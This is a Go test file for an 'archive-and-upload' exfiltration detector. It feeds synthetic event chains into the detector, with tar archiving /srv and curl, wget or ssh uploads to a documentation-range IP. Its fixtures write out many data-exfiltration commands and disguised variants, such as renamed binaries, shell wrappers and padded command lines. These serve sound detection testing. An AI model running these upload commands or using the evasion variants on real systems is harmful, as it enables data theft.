package detect

import (
	"fmt"
	"reflect"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

// Positions of the events stage{} adds (twelve files): the archiver, twelve
// reads, the archive, the upload and its connection.
const (
	evArchive = 13
	evUpload  = 14
	evConnect = 15
)

func found(t *testing.T, b *tb, cfgs ...Config) []Finding {
	t.Helper()
	return only(b.run(cfgs...), "archive-and-upload")
}

func TestAnUploaderIsRecognisedHoweverItIsWritten(t *testing.T) {
	for name, edit := range map[string]func(b *tb){
		"a relative path from the archive's directory": func(b *tb) {
			b.evs[evUpload].Cmd, b.evs[evUpload].Attrs = "curl -T ./c.tgz https://203.0.113.80/in", kv{"cwd": "/tmp"}
		},
		"a bare name from the archive's directory": func(b *tb) {
			b.evs[evUpload].Cmd, b.evs[evUpload].Attrs = "curl -T c.tgz https://203.0.113.80/in", kv{"cwd": "/tmp"}
		},
		"an archive path that is not clean": func(b *tb) { b.evs[evArchive].Path = "/tmp/./c.tgz" },
		"a path with dots":                  func(b *tb) { b.evs[evUpload].Cmd = "curl -T /tmp/../tmp/./c.tgz https://203.0.113.80/in" },
		"a relative path that climbs": func(b *tb) {
			b.evs[evUpload].Cmd, b.evs[evUpload].Attrs = "curl -T ../../tmp/c.tgz https://203.0.113.80/in", kv{"cwd": "/home/bob"}
		},
		"double quotes": func(b *tb) { b.evs[evUpload].Cmd = `curl -T "/tmp/c.tgz" https://203.0.113.80/in` },
		"single quotes": func(b *tb) { b.evs[evUpload].Cmd = `curl -T '/tmp/c.tgz' https://203.0.113.80/in` },
		"curl's @ form": func(b *tb) { b.evs[evUpload].Cmd = `curl --data-binary @/tmp/c.tgz https://203.0.113.80/in` },
		"a form field": func(b *tb) {
			b.evs[evUpload].Cmd = `curl -F 'file=@/tmp/c.tgz;type=application/gzip' https://203.0.113.80/in`
		},
		"an option with a value": func(b *tb) { b.evs[evUpload].Cmd = `curl --upload-file=/tmp/c.tgz https://203.0.113.80/in` },
		"a short option joined":  func(b *tb) { b.evs[evUpload].Cmd = `curl -T/tmp/c.tgz https://203.0.113.80/in` },
		"a multi-call binary": func(b *tb) {
			b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/bin/busybox", "wget --post-file /tmp/c.tgz https://203.0.113.80/in"
		},
		"a renamed binary with its short name": func(b *tb) {
			b.evs[evUpload].Exe, b.evs[evUpload].Cmd, b.evs[evUpload].Attrs = "/tmp/up", "up /tmp/c.tgz https://203.0.113.80/in", kv{"comm": "curl"}
		},
		"a login-shell style name": func(b *tb) {
			b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/tmp/up", "-curl -T /tmp/c.tgz https://203.0.113.80/in"
		},
		"a path with a space, quoted": func(b *tb) {
			b.evs[evArchive].Path = "/tmp/my archive.tgz"
			b.evs[evUpload].Cmd = `curl -T '/tmp/my archive.tgz' https://203.0.113.80/in`
		},
		"a path with a space, escaped": func(b *tb) {
			b.evs[evArchive].Path = "/tmp/my archive.tgz"
			b.evs[evUpload].Cmd = `curl -T /tmp/my\ archive.tgz https://203.0.113.80/in`
		},
		"an archive whose path could not be resolved": func(b *tb) {
			b.evs[evArchive].Path, b.evs[evArchive].Attrs = "c.tgz", kv{"path_unresolved": "yes"}
			b.evs[evUpload].Cmd = "curl -T /anywhere/c.tgz https://203.0.113.80/in"
		},
	} {
		b := newTB(t)
		stage{}.apply(b)
		edit(b)
		fs := found(t, b)
		if len(fs) != 1 || !fs[0].Strong() || fs[0].Confidence != 0.7 {
			t.Errorf("%s: %d findings", name, len(fs))
		}
	}
}

func TestAnUploaderBehindAShellOrAScriptIsFlaggedLessSure(t *testing.T) {
	for name, edit := range map[string]func(b *tb){
		"a shell's command string": func(b *tb) {
			b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/bin/sh", `sh -c 'curl -T /tmp/c.tgz https://203.0.113.80/in'`
		},
		"a script named for the tool": func(b *tb) {
			b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/usr/bin/python3", "python3 /opt/tools/rclone.py /tmp/c.tgz"
		},
	} {
		b := newTB(t)
		stage{}.apply(b)
		edit(b)
		fs := found(t, b)
		if len(fs) != 1 || fs[0].Confidence != 0.6 || fs[0].Attrs["via"] != "interpreter" || !fs[0].Strong() {
			t.Errorf("%s: %+v", name, fs)
		}
	}
	// A shell that runs something else is not an uploader.
	b := newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/bin/sh", `sh -c 'cat /tmp/c.tgz'`
	if len(found(t, b)) != 0 {
		t.Error("a shell is not an uploader")
	}
}

func TestAFileWithTheSameNameElsewhereIsNotTheArchive(t *testing.T) {
	for name, edit := range map[string]func(b *tb){
		"another directory": func(b *tb) { b.evs[evUpload].Cmd = "curl -T /home/x/c.tgz https://203.0.113.80/in" },
		"a relative path from there": func(b *tb) {
			b.evs[evUpload].Cmd, b.evs[evUpload].Attrs = "curl -T ./c.tgz https://203.0.113.80/in", kv{"cwd": "/home/x"}
		},
		"a bare name, no directory known": func(b *tb) {
			b.evs[evUpload].Cmd = "curl -T c.tgz https://203.0.113.80/in"
		},
		"a longer name": func(b *tb) { b.evs[evUpload].Cmd = "curl -T /tmp/c.tgz.bak https://203.0.113.80/in" },
		"an unresolved archive and another name": func(b *tb) {
			b.evs[evArchive].Path, b.evs[evArchive].Attrs = "c.tgz", kv{"path_unresolved": "yes"}
			b.evs[evUpload].Cmd = "curl -T /anywhere/other.tgz https://203.0.113.80/in"
		},
		"the directory": func(b *tb) { b.evs[evUpload].Cmd = "curl -T /tmp https://203.0.113.80/in" },
	} {
		b := newTB(t)
		stage{}.apply(b)
		edit(b)
		if got := found(t, b); len(got) != 0 {
			t.Errorf("%s: %s", name, got[0].Summary)
		}
	}
}

// family adds an upload (pid 601) and a chain of descendants, the last of which
// connects. gaps are how long after the upload each child starts.
func family(t *testing.T, gens int, gap time.Duration, siblings bool) *tb {
	b := newTB(t)
	stage{}.apply(b)
	b.evs = b.evs[:evConnect] // drop the uploader's own connection
	at := h(30) + 13*time.Second + 2*time.Minute
	parent := 601
	for g := 1; g <= gens; g++ {
		pid := 601 + g
		ppid := parent
		if siblings {
			ppid = 4000 // not a descendant
		}
		b.add(at+time.Duration(g)*gap, event.Exec, event.Event{PID: pid, PPID: ppid, Exe: "/usr/bin/ssh", Cmd: "ssh -x host"})
		parent = pid
	}
	b.add(at+time.Duration(gens)*gap+time.Second, event.NetConn, event.Event{PID: 601 + gens, DstIP: "203.0.113.80", DstPort: 22})
	return b
}

func TestAConnectionByAProcessTheUploaderStartedCounts(t *testing.T) {
	// scp starts ssh, which connects.
	for gens, want := range map[int]int{1: 1, 2: 1, 3: 1, 4: 0} {
		all := found(t, family(t, gens, time.Second, false))
		fs := real(all)
		if len(fs) != want {
			t.Errorf("%d generations: %d findings", gens, len(fs))
		}
		if want == 1 && (fs[0].Attrs["connected_by"] != fmt.Sprint(601+gens) || fs[0].Count != 17) {
			t.Errorf("%d generations: %+v", gens, fs[0])
		}
		// A process started past the third generation is out of reach, and the report says so.
		if (limited(all) != nil) != (gens == 4) {
			t.Errorf("%d generations: the cut is reported only when something was out of reach", gens)
		}
	}
	if got := found(t, family(t, 1, time.Second, true)); len(got) != 0 {
		t.Error("a process that is not a descendant is not the uploader's")
	}
	if got := found(t, family(t, 1, 5*time.Minute+time.Second, false)); len(got) != 0 {
		t.Error("a child started after the window is not part of it")
	}
	if got := found(t, family(t, 1, 4*time.Minute, false)); len(got) != 1 {
		t.Error("a child started inside the window is")
	}
}

// kids adds n children of the uploader, in order, and has the listed ones open a connection.
func kids(t *testing.T, n int, connecting ...int) *tb {
	b := newTB(t)
	stage{}.apply(b)
	b.evs = b.evs[:evConnect]
	at := h(30) + 13*time.Second + 2*time.Minute
	for i := 1; i <= n; i++ {
		b.add(at+time.Duration(i)*time.Millisecond, event.Exec, event.Event{PID: 700 + i, PPID: 601, Exe: "/bin/true"})
	}
	for _, k := range connecting {
		b.add(at+time.Second, event.NetConn, event.Event{PID: 700 + k, DstIP: "203.0.113.80", DstPort: 443})
	}
	return b
}

func TestAnUploaderWithManyChildrenKeepsTheOnesThatConnect(t *testing.T) {
	// Sixty-three children fit with the uploader itself.
	all := found(t, kids(t, 63, 63))
	if len(real(all)) != 1 || limited(all) != nil {
		t.Fatalf("63 children: %d findings, cut reported %v", len(real(all)), limited(all) != nil)
	}
	// Seventy do not. The one that connects is kept though it is the last, and the cut is said.
	all = found(t, kids(t, 70, 70))
	if len(real(all)) != 1 || limited(all) == nil || real(all)[0].Attrs["connected_by"] != "770" {
		t.Fatalf("70 children, the last connecting: %d findings, cut reported %v", len(real(all)), limited(all) != nil)
	}
	// With none connecting there is nothing to find, but the cut is still said.
	all = found(t, kids(t, 70))
	if len(real(all)) != 0 || limited(all) == nil {
		t.Fatalf("%d findings, cut reported %v", len(real(all)), limited(all) != nil)
	}
	// With more connecting children than there is room for, a connection is found and the cut is said.
	var conn []int
	for i := 1; i <= 70; i++ {
		conn = append(conn, i)
	}
	all = found(t, kids(t, 70, conn...))
	if len(real(all)) != 1 || limited(all) == nil {
		t.Fatalf("%d findings", len(real(all)))
	}
}

func padding(n int) string {
	s := ""
	for i := 0; i < n; i++ {
		s += " x"
	}
	return s
}

func TestACommandLineCutShortIsMatchedAsText(t *testing.T) {
	// Too many words to read one by one: the archive is word 130.
	b := newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl" + padding(128) + " /tmp/c.tgz"
	all := found(t, b)
	f := real(all)
	if len(f) != 1 || f[0].Confidence != 0.6 || f[0].Attrs["command_line_cut"] != "yes" || !f[0].Strong() {
		t.Fatalf("%+v", f)
	}
	if l := limited(all); l == nil || l.Attrs["command_lines_cut"] != "1" {
		t.Fatalf("the cut is counted and reported: %+v", l)
	}
	// Too long to read word by word, the name beyond 4096 bytes.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl" + padding(2100) + " /tmp/c.tgz"
	if f := real(found(t, b)); len(f) != 1 || f[0].Attrs["command_line_cut"] != "yes" {
		t.Fatalf("%+v", f)
	}
	// The base name alone is enough in a cut line.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl" + padding(2100) + " ./c.tgz"
	if f := real(found(t, b)); len(f) != 1 {
		t.Fatal("a cut command line that names the file's base is matched")
	}
	// A cut line that can be read to its end and does not name the archive is no match; the cut is still counted.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl" + padding(130) + " /tmp/other.tgz"
	all = found(t, b)
	if len(real(all)) != 0 || limited(all) == nil {
		t.Fatalf("%d findings", len(real(all)))
	}
	// A line of exactly 128 words is read in full: no cut.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl" + padding(126) + " /tmp/c.tgz"
	all = found(t, b)
	if f := real(all); len(f) != 1 || f[0].Attrs["command_line_cut"] != "" || limited(all) != nil {
		t.Fatalf("128 words are read: %+v", f)
	}
}

func TestACommandLineTheParserCutCannotBeRuledOut(t *testing.T) {
	pad := make([]byte, 6000)
	for i := range pad {
		pad[i] = 'p'
	}
	cmd := event.Cut("curl -T "+string(pad)+" /tmp/c.tgz https://203.0.113.80/in", 4096)
	if _, ok := event.Truncated(cmd); !ok {
		t.Fatal("the fixture should be cut")
	}
	b := newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = cmd
	all := found(t, b)
	f := real(all)
	if len(f) != 1 || f[0].Confidence != 0.6 || f[0].Attrs["command_line_cut"] != "yes" || limited(all) == nil {
		t.Fatalf("a line the parser cut may have named the archive: %+v", f)
	}
	// A program that is not an uploader is not made one by a long line.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Exe, b.evs[evUpload].Cmd = "/bin/cat", event.Cut("cat "+string(pad), 4096)
	if len(found(t, b)) != 0 {
		t.Error("a long line from a program that is not an uploader")
	}
	// Longer than the hard limit, from a source that did not cut it.
	b = newTB(t)
	stage{}.apply(b)
	b.evs[evUpload].Cmd = "curl " + fmt.Sprintf("%070000d", 0) + " https://203.0.113.80/in"
	if f := real(found(t, b)); len(f) != 1 || f[0].Attrs["command_line_cut"] != "yes" {
		t.Fatalf("a command line past the hard limit: %+v", f)
	}
}

func TestShellFieldsReadsWordsAsAShellDoes(t *testing.T) {
	for in, want := range map[string][]string{
		`a b  c`:            {"a", "b", "c"},
		`a 'b c' d`:         {"a", "b c", "d"},
		`a "b c" d`:         {"a", "b c", "d"},
		`a b\ c d`:          {"a", "b c", "d"},
		`a "b \"c\" d"`:     {"a", `b "c" d`},
		`a 'it'\''s'`:       {"a", "it's"},
		`a "" b`:            {"a", "", "b"},
		`a 'unterminated b`: {"a", "unterminated b"},
		"a\tb\nc":           {"a", "b", "c"},
		`curl -T/tmp/x`:     {"curl", "-T/tmp/x"},
		``:                  nil,
		`a "b\\c"`:          {"a", `b\c`},
	} {
		got, _ := shellFields(in, 100)
		if len(got) == 0 && len(want) == 0 {
			continue
		}
		if !reflect.DeepEqual(got, want) {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
	if got, cut := shellFields("a b c d e f", 3); len(got) != 3 || !cut {
		t.Errorf("%q %v", got, cut)
	}
	if got, cut := shellFields("a b c   ", 3); len(got) != 3 || cut {
		t.Errorf("words used up with only space left is not a cut: %q %v", got, cut)
	}
	if _, cut := shellFields("a b c", 3); cut {
		t.Error("exactly the words allowed is not a cut")
	}
	long := make([]byte, 10000)
	for i := range long {
		long[i] = 'x'
	}
	if got, cut := shellFields(string(long), 3); len(got) != 1 || len(got[0]) != 4096 || !cut {
		t.Errorf("only the first 4096 bytes are read: %d %v", len(got[0]), cut)
	}
	if got, cut := shellFields(string(long[:4096]), 3); len(got) != 1 || cut {
		t.Error("exactly 4096 bytes is not a cut")
	}
}

func TestArgCandidates(t *testing.T) {
	for in, want := range map[string][]string{
		"/tmp/x":              {"/tmp/x"},
		"@/tmp/x":             {"@/tmp/x", "/tmp/x"},
		"file=@/tmp/x;type=y": {"file=@/tmp/x;type=y", "y", "/tmp/x"},
		"--upload-file=/x":    {"--upload-file=/x", "/x"},
		"-T/tmp/x":            {"-T/tmp/x", "/tmp/x"},
		"-T":                  {"-T"},
		"--post-file":         {"--post-file"},
	} {
		got := argCandidates(in)
		if !reflect.DeepEqual(got, want) {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}

// archives adds n complete archive-and-upload chains, each with its own
// processes and paths, one every ten minutes.
func archives(b *tb, n int) {
	for i := 0; i < n; i++ {
		at := h(30) + time.Duration(i)*10*time.Minute
		pid := 1000 + 10*i
		b.add(at, event.Exec, event.Event{PID: pid, Exe: "/bin/tar", Cmd: fmt.Sprintf("tar czf /tmp/c%d.tgz /srv", i)})
		for j := 0; j < 12; j++ {
			b.add(at+time.Duration(j+1)*time.Second, event.FileRead, event.Event{PID: pid, Path: fmt.Sprintf("/srv/%d/%d", i, j)})
		}
		b.add(at+20*time.Second, event.FileCreate, event.Event{PID: pid, Path: fmt.Sprintf("/tmp/c%d.tgz", i)})
		b.add(at+time.Minute, event.Exec, event.Event{PID: pid + 1, Exe: "/usr/bin/curl", Cmd: fmt.Sprintf("curl -T /tmp/c%d.tgz https://203.0.113.80/in", i)})
		b.add(at+time.Minute+time.Second, event.NetConn, event.Event{PID: pid + 1, DstIP: "203.0.113.80", DstPort: 443})
	}
}

// real leaves out the findings that only say a limit was reached.
func real(fs []Finding) []Finding {
	var out []Finding
	for _, f := range fs {
		if f.Attrs["limited"] != "yes" {
			out = append(out, f)
		}
	}
	return out
}

func limited(fs []Finding) *Finding {
	for i := range fs {
		if fs[i].Attrs["limited"] == "yes" {
			return &fs[i]
		}
	}
	return nil
}

func TestOnlySomeArchiverRunsAreCheckedAHostAndTheCutIsSaid(t *testing.T) {
	b := newTB(t)
	archives(b, 5)
	fs := found(t, b, Config{ArchiveCandidates: 3})
	if l := limited(fs); l == nil || l.Severity != Low || l.Strong() || l.Attrs["archivers_skipped"] != "2" || l.Host != "web1" {
		t.Fatalf("the cut is reported: %+v", l)
	}
	if n := len(fs) - 1; n != 3 {
		t.Fatalf("the first three runs are checked: %d findings", n)
	}
	// Exactly the limit is not a cut.
	if fs := found(t, b, Config{ArchiveCandidates: 5}); len(fs) != 5 || limited(fs) != nil {
		t.Fatalf("%d findings", len(fs))
	}
	// The limit is per host: six runs split over two hosts are three each.
	b = newTB(t)
	archives(b, 6)
	for i := range b.evs {
		if (b.evs[i].PID-1000)/10%2 == 1 {
			b.evs[i].Host = "db1"
		}
	}
	if fs := found(t, b, Config{ArchiveCandidates: 3}); limited(fs) != nil || len(fs) != 6 {
		t.Fatalf("three runs on each of two hosts are within a limit of three: %d", len(fs))
	}
	fs = found(t, b, Config{ArchiveCandidates: 2})
	cuts := 0
	for _, f := range fs {
		if f.Attrs["limited"] == "yes" && f.Attrs["archivers_skipped"] == "1" {
			cuts++
		}
	}
	if cuts != 2 || len(fs) != 6 {
		t.Fatalf("each host is cut once: %d cuts, %d findings", cuts, len(fs))
	}
}

func TestACutIsSaidForEveryLimit(t *testing.T) {
	// Too many events for one archiver run.
	b := newTB(t)
	at := h(30)
	b.add(at, event.Exec, event.Event{PID: 600, Exe: "/bin/tar", Cmd: "tar czf /tmp/c.tgz /srv"})
	for j := 0; j < 5001; j++ {
		b.add(at+time.Second+time.Duration(j)*time.Microsecond, event.FileRead, event.Event{PID: 600, Path: fmt.Sprintf("/srv/%d", j%20)})
	}
	if l := limited(found(t, b)); l == nil {
		t.Error("an archiver with too many events is cut, and it is said")
	}
	b = newTB(t)
	b.add(at, event.Exec, event.Event{PID: 600, Exe: "/bin/tar", Cmd: "tar czf /tmp/c.tgz /srv"})
	for j := 0; j < 5000; j++ {
		b.add(at+time.Second+time.Duration(j)*time.Microsecond, event.FileRead, event.Event{PID: 600, Path: fmt.Sprintf("/srv/%d", j%20)})
	}
	if l := limited(found(t, b)); l != nil {
		t.Error("one fewer than the limit is not a cut")
	}

	// Too many uploaders in the window: the real one is the n-th.
	for n, wantFound := range map[int]bool{500: true, 501: false} {
		b = newTB(t)
		stage{}.apply(b)
		real := b.evs[evUpload].Time
		for i := 0; i < n-1; i++ {
			b.add(real.Sub(t0)-time.Duration(n-1-i)*time.Millisecond-time.Millisecond, event.Exec, event.Event{PID: 5000 + i, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/other.tgz https://203.0.113.80/in"})
		}
		fs := found(t, b)
		if got := len(fs) - boolInt(limited(fs) != nil); (got == 1) != wantFound || (limited(fs) != nil) != !wantFound {
			t.Errorf("the real upload is number %d of the uploaders: %d findings, cut reported %v", n, len(fs), limited(fs) != nil)
		}
	}

	// Too many events for one uploader's connection.
	for n, wantFound := range map[int]bool{999: true, 1000: false} {
		b = newTB(t)
		stage{}.apply(b)
		b.evs = b.evs[:evConnect]
		up := b.evs[evUpload].Time.Sub(t0)
		for i := 0; i < n; i++ {
			b.add(up+time.Duration(i+1)*time.Microsecond, event.FileRead, event.Event{PID: 601, Path: "/etc/hosts"})
		}
		b.add(up+time.Second, event.NetConn, event.Event{PID: 601, DstIP: "203.0.113.80", DstPort: 443})
		fs := found(t, b)
		if got := len(fs) - boolInt(limited(fs) != nil); (got == 1) != wantFound || (limited(fs) != nil) != !wantFound {
			t.Errorf("%d events before the connection: %d findings, cut reported %v", n, len(fs), limited(fs) != nil)
		}
	}
}

func boolInt(b bool) int {
	if b {
		return 1
	}
	return 0
}

func TestAProcessIDRepeatedByChildrenIsCountedOnce(t *testing.T) {
	b := newTB(t)
	stage{}.apply(b)
	b.evs = b.evs[:evConnect]
	at := h(30) + 13*time.Second + 2*time.Minute
	for i := 1; i <= 70; i++ {
		b.add(at+time.Duration(i)*time.Millisecond, event.Exec, event.Event{PID: 700, PPID: 601, Exe: "/bin/true"})
	}
	b.add(at+time.Second, event.Exec, event.Event{PID: 800, PPID: 601, Exe: "/usr/bin/ssh"})
	b.add(at+2*time.Second, event.NetConn, event.Event{PID: 800, DstIP: "203.0.113.80", DstPort: 22})
	if got := found(t, b); len(got) != 1 {
		t.Fatalf("a child that repeats a process ID does not crowd out the others: %d findings", len(got))
	}
}

func TestAnArchiverHasTenMinutesToReadAndMakeItsArchive(t *testing.T) {
	build := func(readsAt, madeAt time.Duration) *tb {
		b := newTB(t)
		at := h(30)
		b.add(at, event.Exec, event.Event{PID: 600, Exe: "/bin/tar", Cmd: "tar czf /tmp/c.tgz /srv"})
		for i := 0; i < 12; i++ {
			b.add(at+readsAt+time.Duration(i)*time.Millisecond, event.FileRead, event.Event{PID: 600, Path: fmt.Sprintf("/srv/%d", i)})
		}
		b.add(at+madeAt, event.FileCreate, event.Event{PID: 600, Path: "/tmp/c.tgz"})
		b.add(at+madeAt+time.Minute, event.Exec, event.Event{PID: 601, Exe: "/usr/bin/curl", Cmd: "curl -T /tmp/c.tgz https://203.0.113.80/in"})
		b.add(at+madeAt+time.Minute+time.Second, event.NetConn, event.Event{PID: 601, DstIP: "203.0.113.80", DstPort: 443})
		return b
	}
	if got := found(t, build(9*time.Minute, 10*time.Minute)); len(got) != 1 {
		t.Error("an archive made exactly ten minutes in is inside the window")
	}
	if got := found(t, build(10*time.Minute+30*time.Second, 10*time.Minute+31*time.Second)); len(got) != 0 {
		t.Error("reads after ten minutes are not the archiver's")
	}
}
